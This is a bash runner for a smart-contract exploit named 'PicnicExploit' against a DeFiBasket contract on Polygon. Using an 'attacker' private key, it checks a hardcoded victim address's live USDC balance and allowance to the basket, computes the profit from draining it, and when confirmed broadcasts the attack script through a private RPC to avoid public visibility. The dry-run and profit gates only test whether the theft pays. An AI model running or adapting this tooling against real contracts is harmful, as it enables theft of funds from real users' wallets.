#!/usr/bin/env bash
# EX-290 Picnic / DeFi Basket guarded runner. NO-GO at live state (max net ~$0.65 < $5).
# Safety: default is PREFLIGHT + DRY-RUN (forge script simulation, NO broadcast).
# Broadcast only if CONFIRM_BROADCAST=YES and every preflight gate passes.
set -euo pipefail

DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$DIR"

: "${RPC_URL:?set RPC_URL to a Polygon (chain id 137) RPC endpoint}"
: "${PRIVATE_KEY:?set PRIVATE_KEY for the attacker EOA (never commit)}"

CHAIN_ID_EXPECTED=137
BASKET=0xee13C86EE4eb1EC3a05E2cc3AB70576F31666b3b
USDC=0x3c499c542cEF5E3811e1192ce70d8cC03d5c3359
VICTIM=${VICTIM:-0x15306610741d09355F6D6F68a963b40CF7580e10}
EXPECTED_BASKET_KECCAK=0xd6c44e8b890efb59112c57578715e8474d592510647e78fcf69585a2c657c555
MIN_PROFIT_USD="${MIN_PROFIT_USD:-5}"
MIN_OUT_USDC="${MIN_OUT_USDC:-0}"
SUBMIT_RPC="${PRIVATE_RPC_URL:-$RPC_URL}"

echo "[1/7] chain-id check"
CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
if [ "$CHAIN_ID" != "$CHAIN_ID_EXPECTED" ]; then echo "ABORT: chain-id $CHAIN_ID != $CHAIN_ID_EXPECTED"; exit 1; fi

echo "[2/7] DeFiBasket bytecode check"
CODE="$(cast code "$BASKET" --rpc-url "$RPC_URL")"
ACTUAL_KECCAK="$(cast keccak "$CODE")"
if [ "$ACTUAL_KECCAK" != "$EXPECTED_BASKET_KECCAK" ]; then
  echo "ABORT: DeFiBasket codehash changed: $ACTUAL_KECCAK != $EXPECTED_BASKET_KECCAK"; exit 1
fi
echo "DeFiBasket codehash OK ($ACTUAL_KECCAK)"

echo "[3/7] victim live allowance/balance read"
BAL="$(cast call "$USDC" 'balanceOf(address)(uint256)' "$VICTIM" --rpc-url "$RPC_URL" | awk '{print $1}')"
ALLOW="$(cast call "$USDC" 'allowance(address,address)(uint256)' "$VICTIM" "$BASKET" --rpc-url "$RPC_URL" | awk '{print $1}')"
echo "victim=$VICTIM USDC_balance=$BAL allowance=$ALLOW"
if python3 - "$BAL" "$ALLOW" <<'PY'
import sys
sys.exit(0 if int(sys.argv[1]) > 0 and int(sys.argv[2]) >= int(sys.argv[1]) else 1)
PY
then :; else echo "ABORT: victim has no live balance/allowance to DeFiBasket"; exit 1; fi
AMOUNT="$BAL"
if [ "$MIN_OUT_USDC" = "0" ]; then
  # default minOut = 99.9% of amount minus 0.1% protocol fee
  MIN_OUT_USDC="$(python3 - "$AMOUNT" <<'PY'
import sys
amt=int(sys.argv[1]); print(amt - amt//1000)
PY
)"
fi

echo "[4/7] economic gate (live gas price + USDC price override)"
GAS_PRICE="$(cast gas-price --rpc-url "$RPC_URL")"
PROFIT_USD="$(python3 - "$AMOUNT" "$GAS_PRICE" "${POL_PRICE_USD:-0.05382666}" "${USDC_PRICE_USD:-0.999809}" <<'PY'
import sys
amt=int(sys.argv[1]); gasp=int(sys.argv[2]); pol=float(sys.argv[3]); usdc=float(sys.argv[4])
GAS_TOP=1396895  # measured fresh fork: deploy attacker + attack (conservative)
gross=(amt/1e6)*0.999*usdc
gas=(GAS_TOP*gasp/1e18)*pol
print(f"{gross-gas:.6f}")
PY
)"
echo "expected top-victim net after Polygon gas only: \$$PROFIT_USD"
if python3 - "$PROFIT_USD" "$MIN_PROFIT_USD" <<'PY'
import sys
sys.exit(0 if float(sys.argv[1]) < float(sys.argv[2]) else 1)
PY
then
  echo "ABORT: expected net \$$PROFIT_USD < MIN_PROFIT_USD \$$MIN_PROFIT_USD (live NO-GO; set MIN_PROFIT_USD=0.01 only to inspect a simulation)"
  exit 1
fi

echo "[5/7] broadcast confirmation gate"
if [ "${CONFIRM_BROADCAST:-NO}" != "YES" ]; then
  echo "DRY-RUN (default): forge script simulation only, no transactions broadcast."
  echo "For a private submission set PRIVATE_RPC_URL=https://polygon.rpc.blxrbdn.com and CONFIRM_BROADCAST=YES."
  forge script PicnicExploit.s.sol:PicnicExploitScript -vvvv --rpc-url "$RPC_URL"
  exit 0
fi
if [ "$MIN_OUT_USDC" = "0" ]; then echo "ABORT: nonzero MIN_OUT_USDC required before broadcast"; exit 1; fi

echo "[6/7] sender balance / address check"
SENDER="$(cast wallet address --private-key "$PRIVATE_KEY")"
echo "sender=$SENDER"
POL_BAL="$(cast balance "$SENDER" --rpc-url "$RPC_URL")"
echo "sender POL balance=$POL_BAL wei (needs >= ~0.4 POL for 1.4M gas at 275 gwei)"
if python3 - "$POL_BAL" <<'PY'
import sys
sys.exit(0 if int(sys.argv[1]) > 0 else 1)
PY
then :; else echo "ABORT: sender has zero POL"; exit 1; fi

echo "[7/7] BROADCASTING via $SUBMIT_RPC (prefer bloXroute Polygon Protect RPC)"
export MIN_OUT_USDC
forge script PicnicExploit.s.sol:PicnicExploitScript -vvvv --rpc-url "$SUBMIT_RPC" --broadcast
